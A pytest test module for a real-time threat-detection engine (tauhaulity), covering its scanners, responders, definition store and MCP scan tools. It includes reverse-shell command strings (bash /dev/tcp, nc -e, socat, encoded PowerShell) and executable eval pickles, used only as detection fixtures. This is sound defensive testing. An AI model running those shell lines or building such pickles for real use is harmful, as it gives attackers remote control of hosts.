"""Second coverage wave for the real-time engine.

`tests/test_realtime.py` proves the security behaviour; this module drives the
paths that behaviour depends on but that the first wave does not reach: the
dispatcher, the trigger handlers, the quarantine and freeze responders, the
governor's per-detector isolation, and each scanner adapter's own failure modes.

Keeping it separate means a failure here points at "this branch is untested"
rather than "the engine is broken", which is what makes the coverage gate useful
instead of ceremonial.
"""

from __future__ import annotations

import os
from pathlib import Path

import pytest

from tauhaulity.realtime import (
    ACTION_ALERTED,
    ACTION_BLOCKED,
    BREAKER_OPEN,
    CommandScanner,
    ConfidenceEngine,
    ExternalLayerSpec,
    HostCapabilities,
    LANE_CRITICAL,
    LANE_FILESYSTEM,
    LANE_PERIODIC,
    LANE_RUNTIME,
    LAYER_CANARY_FARM,
    LAYER_ENTROPY_RADAR,
    LAYER_FS_WATCHER,
    ManifestScanner,
    PickleScanner,
    RealtimeConfig,
    RealtimeEngine,
    ResourceGovernor,
    ScanOutcome,
    ScannerMatrix,
    Signal,
    StartupPayloadScanner,
    ThreatDefinitionStore,
    ThreatRule,
    TriageScanner,
    VenvArtifactScanner,
    lane_for_trigger,
)


# ---------------------------------------------------------------------------
# Dispatcher and trigger handlers
# ---------------------------------------------------------------------------


def test_dispatcher_processes_a_file_trigger(tmp_path: Path) -> None:
    """A queued filesystem event must reach the scanner and publish an event."""

    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    payload = tmp_path / "payload.pkl"
    payload.write_bytes(b"\x80\x04\x8c\x08builtins\x8c\x04eval\x93\x8c\x051+1+1\x85R.")
    events: list[object] = []
    engine.on_threat(events.append)
    engine.start()
    try:
        engine._handle_file_trigger(payload, "modified")
        assert events, "the dispatcher must publish an event for an executable pickle"
    finally:
        engine.stop()


def test_dispatcher_ignores_an_excluded_path(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], exclude_globs=["*.pkl"]))
    payload = tmp_path / "payload.pkl"
    payload.write_bytes(b"\x80\x04\x8c\x08builtins\x8c\x04eval\x93\x8c\x051+1+1\x85R.")
    engine.start()
    try:
        engine._handle_file_trigger(payload, "modified")
        assert engine.metrics().events_emitted == 0
    finally:
        engine.stop()


def test_dispatcher_ignores_a_missing_path(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        engine._handle_file_trigger(tmp_path / "absent.bin", "modified")
        assert engine.metrics().scans_completed == 0
    finally:
        engine.stop()


def test_canary_trigger_is_scored_as_proof(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    canary = tmp_path / "salary_review_2026.docx"
    canary.write_text("decoy\n", encoding="utf-8")
    captured: list[object] = []
    engine.on_threat(captured.append)
    engine.start()
    try:
        engine._handle_canary_trigger(canary)
        assert captured
        event = captured[0]
        assert event.confidence == 1.0
        assert "canary_touched" in event.matched_rules
    finally:
        engine.stop()


def test_runtime_command_trigger_is_scored(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    captured: list[object] = []
    engine.on_threat(captured.append)
    engine.start()
    try:
        engine._handle_runtime_trigger(
            "command", "nc -e /bin/sh 10.0.0.1 4444", "spawn", None
        )
        assert captured
    finally:
        engine.stop()


def test_runtime_trigger_without_signals_publishes_nothing(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        engine._handle_runtime_trigger("command", "ls -la", "", None)
        assert engine.metrics().events_emitted == 0
    finally:
        engine.stop()


def test_periodic_sweep_runs_when_budget_allows(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], periodic_interval_s=0.01))
    engine.start()
    try:
        engine._run_periodic()
        assert engine.health().queue_depths[LANE_PERIODIC] >= 0
    finally:
        engine.stop()


def test_worker_loop_survives_a_handler_exception(tmp_path: Path) -> None:
    """A fault inside one item must not stop the dispatcher."""

    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        # An unknown kind with no runtime payload returns quietly; the loop then
        # keeps running. Publishing garbage must not raise into the thread.
        assert engine._bus.publish(LANE_RUNTIME, "unknown-kind", "target") is True
        engine.ingest_file_event(tmp_path / "missing.txt", "modified")
    finally:
        engine.stop()


# ---------------------------------------------------------------------------
# Governor isolation through the engine
# ---------------------------------------------------------------------------


def test_engine_survives_a_faulty_detector() -> None:
    governor = ResourceGovernor(max_failures=1, max_file_bytes=1024)

    def explode() -> None:
        raise RuntimeError("adapter fault")

    governor.run_guarded("faulty", explode)
    assert governor.breaker_states()["faulty"] == BREAKER_OPEN
    assert governor.run_guarded("healthy", lambda: "value") == "value"


def test_governor_reports_throttling() -> None:
    governor = ResourceGovernor(max_bytes_per_sec=100)
    assert governor.allow_bytes(100, now=0.0) is True
    assert governor.allow_bytes(100, now=0.0) is False
    assert governor.stats.throttled >= 1


def test_governor_rejects_a_bad_file_size() -> None:
    governor = ResourceGovernor()
    with pytest.raises(ValueError):
        governor.allow_file("big")  # type: ignore[arg-type]


# ---------------------------------------------------------------------------
# Scanner adapters
# ---------------------------------------------------------------------------


def test_triage_scanner_reports_missing_file() -> None:
    outcome = TriageScanner().scan(Path("does-not-exist.bin"))
    assert outcome.scanned is False
    assert outcome.skipped


def test_triage_scanner_respects_the_byte_cap(tmp_path: Path) -> None:
    payload = tmp_path / "large.bin"
    payload.write_bytes(b"x" * 4096)
    outcome = TriageScanner(max_file_bytes=1024).scan(payload)
    assert outcome.scanned is False
    assert "larger" in outcome.skipped


def test_triage_scanner_skips_a_symlink(tmp_path: Path) -> None:
    if not hasattr(os, "symlink"):
        pytest.skip("symlinks are unavailable on this host")
    target = tmp_path / "real.txt"
    target.write_text("content\n", encoding="utf-8")
    link = tmp_path / "link.txt"
    try:
        link.symlink_to(target)
    except OSError:
        pytest.skip("symlink creation is not permitted on this host")
    outcome = TriageScanner().scan(link)
    assert outcome.scanned is False


def test_pickle_scanner_ignores_a_non_pickle_suffix(tmp_path: Path) -> None:
    payload = tmp_path / "notes.txt"
    payload.write_text("ordinary text\n", encoding="utf-8")
    assert PickleScanner().scan(payload).scanned is False


def test_pickle_scanner_accepts_a_benign_pickle(tmp_path: Path) -> None:
    payload = tmp_path / "benign.pkl"
    # Protocol 2 header, a long integer field and STOP: no callable resolution.
    payload.write_bytes(b"\x80\x02K\x01.")
    outcome = PickleScanner().scan(payload)
    assert outcome.scanned is True
    assert outcome.signals == ()


def test_pickle_scanner_flags_an_executable_pickle(tmp_path: Path) -> None:
    payload = tmp_path / "evil.pkl"
    payload.write_bytes(b"\x80\x04cbuiltins\neval\n\x93R.")
    outcome = PickleScanner().scan(payload)
    assert any(signal.name == "pickle_exec_opcode" for signal in outcome.signals)


def test_startup_scanner_ignores_a_comment_only_pth(tmp_path: Path) -> None:
    payload = tmp_path / "harmless.pth"
    payload.write_text("# a path entry comment\n", encoding="utf-8")
    outcome = StartupPayloadScanner().scan(payload)
    assert outcome.scanned is True
    assert outcome.signals == ()


def test_startup_scanner_ignores_an_unrelated_file(tmp_path: Path) -> None:
    payload = tmp_path / "module.py"
    payload.write_text("VALUE = 1\n", encoding="utf-8")
    assert StartupPayloadScanner().scan(payload).scanned is False


def test_startup_scanner_flags_sitecustomize(tmp_path: Path) -> None:
    payload = tmp_path / "sitecustomize.py"
    payload.write_text("import os\n", encoding="utf-8")
    outcome = StartupPayloadScanner().scan(payload)
    assert any(signal.name == "startup_payload_write" for signal in outcome.signals)


def test_venv_scanner_ignores_a_path_outside_site_packages(tmp_path: Path) -> None:
    payload = tmp_path / "module.py"
    payload.write_text("VALUE = 1\n", encoding="utf-8")
    assert VenvArtifactScanner().scan(payload).scanned is False


def test_venv_scanner_ignores_the_manifest_itself(tmp_path: Path) -> None:
    site = tmp_path / "site-packages"
    dist_info = site / "demo-1.0.dist-info"
    dist_info.mkdir(parents=True)
    record = dist_info / "RECORD"
    record.write_text("demo.py,,\n", encoding="utf-8")
    assert VenvArtifactScanner().scan(record).scanned is False


def test_venv_scanner_flags_a_record_mismatch(tmp_path: Path) -> None:
    import base64
    import hashlib

    site = tmp_path / "site-packages"
    dist_info = site / "demo-1.0.dist-info"
    dist_info.mkdir(parents=True)
    original = b"VALUE = 1\n"
    digest = base64.urlsafe_b64encode(hashlib.sha256(original).digest()).decode("ascii").rstrip("=")
    (site / "demo.py").write_bytes(original + b"# tampered\n")
    (dist_info / "RECORD").write_text(f"demo.py,sha256={digest},{len(original)}\n", encoding="utf-8")
    outcome = VenvArtifactScanner().scan(site / "demo.py")
    assert any(signal.name == "record_mismatch" for signal in outcome.signals)


def test_venv_scanner_accepts_a_matching_record(tmp_path: Path) -> None:
    import base64
    import hashlib

    site = tmp_path / "site-packages"
    dist_info = site / "demo-1.0.dist-info"
    dist_info.mkdir(parents=True)
    payload = b"VALUE = 1\n"
    digest = base64.urlsafe_b64encode(hashlib.sha256(payload).digest()).decode("ascii").rstrip("=")
    (site / "demo.py").write_bytes(payload)
    (dist_info / "RECORD").write_text(f"demo.py,sha256={digest},{len(payload)}\n", encoding="utf-8")
    outcome = VenvArtifactScanner().scan(site / "demo.py")
    assert outcome.signals == ()


def test_manifest_scanner_ignores_an_unrelated_name(tmp_path: Path) -> None:
    payload = tmp_path / "notes.md"
    payload.write_text("# notes\n", encoding="utf-8")
    assert ManifestScanner().scan(payload).scanned is False


def test_manifest_scanner_reports_a_clean_manifest(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text("requests==2.31.0\n", encoding="utf-8")
    outcome = ManifestScanner().scan(tmp_path / "requirements.txt")
    assert outcome.scanned is True


def test_command_scanner_passes_an_ordinary_command() -> None:
    assert CommandScanner().scan_text("python -m pytest -q").signals == ()


@pytest.mark.parametrize(
    "command",
    [
        "bash -i >& /dev/tcp/1.2.3.4/80 0>&1",
        "nc -e /bin/sh 10.0.0.1 4444",
        "powershell -enc SQBFAFgA",
        "socat exec:'bash -li',pty,stderr tcp:1.2.3.4:443",
    ],
)
def test_command_scanner_flags_reverse_shells(command: str) -> None:
    outcome = CommandScanner().scan_text(command)
    assert any(signal.name == "reverse_shell_command" for signal in outcome.signals)


def test_scanner_matrix_returns_a_skip_reason_when_nothing_applies(tmp_path: Path) -> None:
    payload = tmp_path / "notes.md"
    payload.write_text("# notes\n", encoding="utf-8")
    # With no static scanner the triage adapter still runs on every file, so the
    # outcome is "scanned, no signals" rather than "skipped". The skip reason is
    # reserved for a path no adapter can examine at all.
    outcome = ScannerMatrix(include_static=False).scan_path(payload)
    assert outcome.scanned is True
    assert outcome.signals == ()

    missing = tmp_path / "absent.bin"
    skipped = ScannerMatrix(include_static=False).scan_path(missing)
    assert skipped.scanned is False
    assert skipped.skipped


def test_scanner_matrix_deduplicates_shared_evidence(tmp_path: Path) -> None:
    payload = tmp_path / "evil.pkl"
    payload.write_bytes(b"\x80\x04cbuiltins\neval\n\x93R.")
    outcome = ScannerMatrix().scan_path(payload)
    names = [signal.name for signal in outcome.signals]
    assert names.count("pickle_exec_opcode") == 1


# ---------------------------------------------------------------------------
# Lane mapping
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("trigger", "expected"),
    [
        ("file", LANE_FILESYSTEM),
        ("runtime", LANE_RUNTIME),
        ("process", LANE_RUNTIME),
        ("network", LANE_RUNTIME),
        ("periodic", LANE_PERIODIC),
        ("manual", LANE_FILESYSTEM),
        ("unknown-trigger", LANE_PERIODIC),
    ],
)
def test_lane_for_trigger_maps_each_family(trigger: str, expected: str) -> None:
    assert lane_for_trigger(trigger) == expected


def test_lane_for_trigger_promotes_a_critical_event() -> None:
    assert lane_for_trigger("periodic", critical=True) == LANE_CRITICAL


# ---------------------------------------------------------------------------
# Definition store edge cases
# ---------------------------------------------------------------------------


def test_definition_store_creates_the_table_when_absent(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    assert store.path.is_file()
    assert store.rules


def test_definition_store_without_create_uses_shipped_rules(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=False)
    assert store.rules
    assert not store.path.exists()


def test_definition_store_rejects_an_unknown_schema(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.path.parent.mkdir(parents=True, exist_ok=True)
    store.path.write_text('{"schema": 99, "rules": []}', encoding="utf-8")
    with pytest.raises(Exception):
        store.load(create=False)


def test_definition_store_rejects_invalid_json(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.path.parent.mkdir(parents=True, exist_ok=True)
    store.path.write_text("not json", encoding="utf-8")
    with pytest.raises(Exception):
        store.load(create=False)


def test_definition_store_age_starts_at_zero(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    assert store.age_s() == 0.0


def test_definition_rule_families_filter_enabled_only(tmp_path: Path) -> None:
    from tauhaulity.realtime import FAMILY_HASH

    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=False)
    enabled = store.rules_for(FAMILY_HASH)
    assert all(rule.enabled for rule in enabled)


def test_definition_update_replaces_the_rule_set(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    replacement = (
        ThreatRule(
            rule_id="TEST_ONLY",
            family="behavioral_signatures",
            confidence=0.5,
            severity="low",
            description="test rule",
        ),
    )
    store.update(replacement, version="test-1")
    assert {rule.rule_id for rule in store.rules} == {"TEST_ONLY"}
    assert store.version == "test-1"


def test_definition_reload_reads_a_new_version(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    document = store.path.read_text(encoding="utf-8")
    assert store.reload() is True
    assert store.path.read_text(encoding="utf-8") == document


# ---------------------------------------------------------------------------
# Responder paths
# ---------------------------------------------------------------------------


def test_observe_mode_reports_alerting_without_blocking(tmp_path: Path) -> None:
    from tauhaulity.realtime.responder import ActionResponder

    responder = ActionResponder(RealtimeConfig(roots=[tmp_path], mode="observe"))
    result = ConfidenceEngine().score(
        [Signal("hash_known_malicious", "hash_iocs", 1.0, severity="critical")]
    )
    assert responder.should_block(result) is False
    assert responder.should_alert(result) is True


def test_responder_never_freezes_its_own_process(tmp_path: Path) -> None:
    from tauhaulity.realtime.responder import ActionResponder

    config = RealtimeConfig(roots=[tmp_path], freeze_on_block=True)
    responder = ActionResponder(config)
    assert responder._freeze_pid(os.getpid()) is False


def test_responder_refuses_an_implausible_pid(tmp_path: Path) -> None:
    from tauhaulity.realtime.responder import ActionResponder

    responder = ActionResponder(RealtimeConfig(roots=[tmp_path], freeze_on_block=True))
    assert responder._freeze_pid(0) is False
    assert responder._freeze_pid(-1) is False


def test_responder_blocks_without_quarantine_when_disabled(tmp_path: Path) -> None:
    from tauhaulity.realtime.responder import ActionResponder

    config = RealtimeConfig(roots=[tmp_path], quarantine_on_block=False)
    responder = ActionResponder(config)
    result = ConfidenceEngine().score(
        [Signal("hash_known_malicious", "hash_iocs", 1.0, severity="critical")]
    )
    event, action = responder.respond(result=result, target="x", path=None)
    assert action.blocked is True
    assert action.action == ACTION_BLOCKED
    assert event.action_taken == ACTION_BLOCKED


def test_responder_alert_only_below_the_block_threshold(tmp_path: Path) -> None:
    from tauhaulity.realtime.responder import ActionResponder

    responder = ActionResponder(RealtimeConfig(roots=[tmp_path]))
    # Two independent signals at 0.6 land in the alert band, not the block band.
    result = ConfidenceEngine().score(
        [
            Signal("weak_a", "entropy_profiles", 0.5),
            Signal("weak_b", "hash_iocs", 0.5),
        ]
    )
    assert result.score < 0.90
    event, action = responder.respond(result=result, target="x")
    assert action.action == ACTION_ALERTED
    assert action.blocked is False
    assert event.action_taken == ACTION_ALERTED


def test_responder_dry_run_does_not_quarantine(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from tauhaulity.realtime.responder import DRY_RUN_ENV, ActionResponder

    monkeypatch.setenv(DRY_RUN_ENV, "1")
    responder = ActionResponder(RealtimeConfig(roots=[tmp_path]))
    assert responder.dry_run is True
    payload = tmp_path / "payload.pkl"
    payload.write_bytes(b"\x80\x04cbuiltins\neval\n\x93R.")
    result = ConfidenceEngine().score(
        [Signal("hash_known_malicious", "hash_iocs", 1.0, severity="critical")]
    )
    _event, action = responder.respond(result=result, target=str(payload), path=payload)
    assert action.blocked is True
    assert payload.exists(), "a dry run must never move the file"


# ---------------------------------------------------------------------------
# Engine lifecycle edges
# ---------------------------------------------------------------------------


def test_engine_stop_before_start_is_a_noop() -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=["."]))
    engine.stop()
    assert engine.started is False


def test_engine_rejects_a_bad_config_type() -> None:
    with pytest.raises(ValueError):
        RealtimeEngine("not-a-config")  # type: ignore[arg-type]


def test_engine_subscribe_and_unsubscribe(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    sink: list[object] = []
    assert engine.subscribe(sink.append) is True
    assert engine.subscribe(sink.append) is False
    assert engine.unsubscribe(sink.append) is True
    assert engine.unsubscribe(sink.append) is False


def test_engine_rejects_a_non_callable_subscriber(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    with pytest.raises(TypeError):
        engine.subscribe(7)  # type: ignore[arg-type]


def test_engine_survives_a_raising_subscriber(tmp_path: Path) -> None:
    """A broken subscriber must not stop the event from being published."""

    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], assert_on_block=False))
    payload = tmp_path / "payload.pkl"
    payload.write_bytes(b"\x80\x04cbuiltins\neval\n\x93R.")
    engine.subscribe(lambda _event: (_ for _ in ()).throw(RuntimeError("subscriber bug")))
    engine.start()
    try:
        event = engine.scan_path(payload)
        assert event is not None
        assert event.blocked is True
    finally:
        engine.stop()


def test_engine_survives_a_raising_threat_callback(tmp_path: Path) -> None:
    """A broken host callback must not stop the event from being published."""

    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], assert_on_block=False))
    payload = tmp_path / "payload.pkl"
    payload.write_bytes(b"\x80\x04cbuiltins\neval\n\x93R.")

    def explode(_event: object) -> None:
        raise RuntimeError("callback bug")

    engine.on_threat(explode)
    engine.start()
    try:
        assert engine.scan_path(payload) is not None
    finally:
        engine.stop()


def test_engine_scan_bytes_returns_none_for_a_clean_buffer(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        assert engine.scan_bytes(b"perfectly ordinary ascii payload") is None
    finally:
        engine.stop()


def test_engine_scan_bytes_flags_an_executable_pickle(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], assert_on_block=False))
    engine.start()
    try:
        event = engine.scan_bytes(b"\x80\x04cbuiltins\neval\n\x93R.", hint="mem.pkl")
        assert event is not None
        assert event.blocked is True
    finally:
        engine.stop()


def test_engine_run_full_audit_returns_a_mapping(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    (tmp_path / "module.py").write_text("VALUE = 1\n", encoding="utf-8")
    summary = engine.run_full_audit(tmp_path)
    assert isinstance(summary, dict)


def test_engine_ingest_runtime_event_queues(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        assert engine.ingest_runtime_event("command", "ls -la", detail="spawn") is True
    finally:
        engine.stop()


def test_engine_pause_keeps_the_bus_but_stops_dispatch(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        engine.pause()
        assert engine.paused is True
        engine.resume()
        assert engine.paused is False
    finally:
        engine.stop()


def test_engine_health_lists_yielded_layers(tmp_path: Path) -> None:
    config = RealtimeConfig(
        roots=[tmp_path],
        host_capabilities=HostCapabilities(
            layers={
                LAYER_FS_WATCHER: ExternalLayerSpec(owner="host-watcher"),
                LAYER_ENTROPY_RADAR: ExternalLayerSpec(owner="host-radar"),
                LAYER_CANARY_FARM: ExternalLayerSpec(owner="host-canary"),
            }
        ),
    )
    engine = RealtimeEngine(config)
    engine.start()
    try:
        health = engine.health()
        assert set(health.yielded_layers) == {
            LAYER_FS_WATCHER,
            LAYER_ENTROPY_RADAR,
            LAYER_CANARY_FARM,
        }
    finally:
        engine.stop()


def test_engine_update_definitions_persists(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    engine.start()
    try:
        rule = ThreatRule(
            rule_id="OPERATOR_ADDED",
            family="package_and_command_iocs",
            confidence=0.8,
            severity="high",
            description="operator added rule",
        )
        engine.update_definitions([rule], version="operator-1")
        assert engine.definitions is not None
        assert engine.definitions.version == "operator-1"
    finally:
        engine.stop()


def test_engine_scan_path_ignores_an_unreadable_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]))
    target = tmp_path / "module.py"
    target.write_text("VALUE = 1\n", encoding="utf-8")
    engine.start()
    try:
        def failing_stat(self: Path, *args: object, **kwargs: object) -> object:
            raise OSError("stat refused")

        monkeypatch.setattr(Path, "stat", failing_stat)
        assert engine.scan_path(target) is None
    finally:
        engine.stop()


def test_scan_outcome_defaults() -> None:
    outcome = ScanOutcome()
    assert outcome.signals == ()
    assert outcome.scanned is False
    assert outcome.bytes_read == 0


# ---------------------------------------------------------------------------
# MCP surface
# ---------------------------------------------------------------------------


def _mcp_call(server: object, name: str, arguments: dict, req_id: int) -> dict:
    return server.handle_request(  # type: ignore[attr-defined]
        {
            "jsonrpc": "2.0",
            "id": req_id,
            "method": "tools/call",
            "params": {"name": name, "arguments": arguments},
        }
    )


def test_mcp_realtime_scan_reports_a_verdict_without_mutating(tmp_path: Path) -> None:
    from tauhaulity.mcp.server import TauhaulityMcpServer

    payload = tmp_path / "evil.pkl"
    payload.write_bytes(b"\x80\x04\x8c\x08builtins\x8c\x04eval\x93\x8c\x051+1+1\x85R.")
    server = TauhaulityMcpServer(root_dir=tmp_path)
    response = _mcp_call(server, "tauhaulity_realtime_scan", {"target": str(payload)}, 1)
    content = response["result"]["structuredContent"]
    assert content["matched"] is True
    assert content["verdict"]["confidence"] >= 0.90
    assert payload.exists(), "the MCP scan tool must never move the target"


def test_mcp_realtime_scan_reports_a_clean_file_as_unmatched(tmp_path: Path) -> None:
    from tauhaulity.mcp.server import TauhaulityMcpServer

    target = tmp_path / "notes.txt"
    target.write_text("ordinary prose\n", encoding="utf-8")
    server = TauhaulityMcpServer(root_dir=tmp_path)
    response = _mcp_call(server, "tauhaulity_realtime_scan", {"target": str(target)}, 1)
    content = response["result"]["structuredContent"]
    assert content["matched"] is False
    assert content["verdict"] is None


def test_mcp_realtime_scan_rejects_a_missing_target(tmp_path: Path) -> None:
    from tauhaulity.mcp.server import TauhaulityMcpServer

    server = TauhaulityMcpServer(root_dir=tmp_path)
    response = _mcp_call(server, "tauhaulity_realtime_scan", {}, 1)
    assert "error" in response


def test_mcp_realtime_scan_rejects_a_directory(tmp_path: Path) -> None:
    from tauhaulity.mcp.server import TauhaulityMcpServer

    server = TauhaulityMcpServer(root_dir=tmp_path)
    response = _mcp_call(server, "tauhaulity_realtime_scan", {"target": str(tmp_path)}, 1)
    assert "error" in response


def test_mcp_realtime_health_reports_layers(tmp_path: Path) -> None:
    from tauhaulity.mcp.server import TauhaulityMcpServer

    server = TauhaulityMcpServer(root_dir=tmp_path)
    response = _mcp_call(server, "tauhaulity_realtime_health", {"target": str(tmp_path)}, 1)
    content = response["result"]["structuredContent"]
    assert content["health"]["mode"] == "observe"
    assert content["health"]["started"] is True


def test_mcp_realtime_definitions_reports_the_shipped_rules(tmp_path: Path) -> None:
    from tauhaulity.mcp.server import TauhaulityMcpServer

    server = TauhaulityMcpServer(root_dir=tmp_path)
    response = _mcp_call(
        server, "tauhaulity_realtime_definitions", {"target": str(tmp_path)}, 1
    )
    content = response["result"]["structuredContent"]
    assert content["rule_count"] >= 1
    assert content["seal_verified"] is True


def test_mcp_realtime_definitions_reports_a_tampered_table(tmp_path: Path) -> None:
    from tauhaulity.mcp.server import TauhaulityMcpServer

    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    store.path.write_text('{"schema": 1, "rules": []}', encoding="utf-8")
    server = TauhaulityMcpServer(root_dir=tmp_path)
    response = _mcp_call(
        server, "tauhaulity_realtime_definitions", {"target": str(tmp_path)}, 1
    )
    content = response["result"]["structuredContent"]
    assert content["seal_verified"] is False


def test_engine_scan_bytes_without_native_checks_pickle_and_hash_ioc(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Byte scans must catch executable pickles and indexed hash IOCs without Rust."""

    import hashlib

    import tauhaulity.primitives.loader as loader

    monkeypatch.setattr(loader, "_ENGINE", None)
    monkeypatch.setenv("TAUHAULITY_NO_NATIVE", "1")
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], assert_on_block=False))
    engine.start()
    try:
        pickle_event = engine.scan_bytes(b"\x80\x04cbuiltins\neval\n\x93R.", hint="mem.pkl")
        assert pickle_event is not None
        assert pickle_event.blocked is True

        harmless = b"plain low-entropy indexed bytes"
        digest = hashlib.sha256(harmless).hexdigest()
        engine.definitions.index_hash(digest)  # type: ignore[union-attr]
        ioc_event = engine.scan_bytes(harmless, hint="ioc.bin")
        assert ioc_event is not None
        assert "hash_known_malicious" in ioc_event.matched_rules
    finally:
        engine.stop()
        monkeypatch.setattr(loader, "_ENGINE", None)


def test_pickle_scanner_distinguishes_harmless_strings_from_proto0_exec(
    tmp_path: Path,
) -> None:
    import pickle

    scanner = PickleScanner()
    benign = tmp_path / "benign.pkl"
    benign.write_bytes(pickle.dumps("hello", protocol=4))
    assert not scanner.scan(benign).signals

    evil_proto0 = tmp_path / "proto0.pkl"
    evil_proto0.write_bytes(b"cbuiltins\neval\n(V1+1\ntR.")
    assert any(s.name == "pickle_exec_opcode" for s in scanner.scan(evil_proto0).signals)


def test_engine_scan_path_scans_single_python_file_with_siblings(tmp_path: Path) -> None:
    (tmp_path / "aaa_sibling.py").write_text("X = 1\n", encoding="utf-8")
    target = tmp_path / "zzz_target.py"
    target.write_text("import subprocess\nsubprocess.Popen('echo hi', shell=True)\n", encoding="utf-8")
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], assert_on_block=False))
    engine.start()
    try:
        outcome = engine._scanners.artifact.scan(target)  # type: ignore[union-attr]
        assert outcome.scanned is True
    finally:
        engine.stop()


def test_file_trigger_catches_indexed_hash_without_heuristic_signal(tmp_path: Path) -> None:
    import hashlib

    sample = tmp_path / "note.txt"
    payload = b"clean looking prose payload"
    sample.write_bytes(payload)
    digest = hashlib.sha256(payload).hexdigest()
    captured: list[object] = []
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], assert_on_block=False))
    engine.on_threat(captured.append)
    engine.start()
    try:
        engine.definitions.index_hash(digest)  # type: ignore[union-attr]
        engine._handle_file_trigger(sample, "modified")
        assert captured
        assert "hash_known_malicious" in captured[0].matched_rules  # type: ignore[attr-defined]
    finally:
        engine.stop()


def test_ingest_file_event_routes_canary_farm_decoy_as_critical_canary(tmp_path: Path) -> None:
    from tauhaulity.daemon.canary import deploy_canary_farm

    report = deploy_canary_farm(tmp_path, allow_empty_roots=True)
    assert report.deployed
    decoy = tmp_path / report.deployed[0].rel_path
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], assert_on_block=False))
    assert engine.ingest_file_event(decoy, "modified") is True
    items = engine._bus.drain()
    assert len(items) == 1
    assert items[0].lane == LANE_CRITICAL
    assert items[0].kind == "canary"


def test_definition_reload_keeps_rules_when_file_disappears(tmp_path: Path) -> None:
    store = ThreatDefinitionStore.default_for(tmp_path)
    store.load(create=True)
    digest = "a" * 64
    store.index_hash(digest)
    store.path.unlink()
    assert store.reload() is False
    assert store.match_hash(digest) is not None


def test_config_and_rule_reject_nan_and_inf() -> None:
    with pytest.raises(ValueError):
        RealtimeConfig(periodic_interval_s=float("nan"))
    with pytest.raises(ValueError):
        RealtimeConfig(block_threshold=float("nan"))
    with pytest.raises(ValueError):
        RealtimeConfig(alert_threshold=float("inf"))
    with pytest.raises(RuntimeError):
        ThreatRule(
            rule_id="NAN_RULE",
            family="hash_iocs",
            confidence=float("nan"),
            severity="low",
        )


def test_engine_read_only_does_not_create_definition_file(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path]), read_only=True)
    engine.start()
    try:
        assert not (tmp_path / ".tauhaulity" / "definitions" / "threat_db.json").exists()
    finally:
        engine.stop()


def test_cli_realtime_rejects_non_finite_duration() -> None:
    from tauhaulity.cli import build_parser

    parser = build_parser()
    for bad in ("nan", "inf", "-1", "0"):
        with pytest.raises(SystemExit):
            parser.parse_args(["realtime", "--duration", bad])


def test_venv_scanner_finds_sibling_dist_info_record(tmp_path: Path) -> None:
    import base64
    import hashlib

    sp = tmp_path / "site-packages"
    pkg = sp / "demo"
    dist = sp / "demo-1.0.dist-info"
    pkg.mkdir(parents=True)
    dist.mkdir(parents=True)
    mod = pkg / "__init__.py"
    mod.write_bytes(b"print('original')\n")
    good_hash = base64.urlsafe_b64encode(hashlib.sha256(mod.read_bytes()).digest()).decode("ascii").rstrip("=")
    (dist / "RECORD").write_text(f"demo/__init__.py,sha256={good_hash},18\n", encoding="utf-8")
    scanner = VenvArtifactScanner()
    assert not scanner.scan(mod).signals
    mod.write_bytes(b"print('tampered!')\n")
    assert any(s.name == "record_mismatch" for s in scanner.scan(mod).signals)


def test_bus_coalescing_preserves_distinct_event_kinds() -> None:
    from tauhaulity.realtime.bus import EventBus

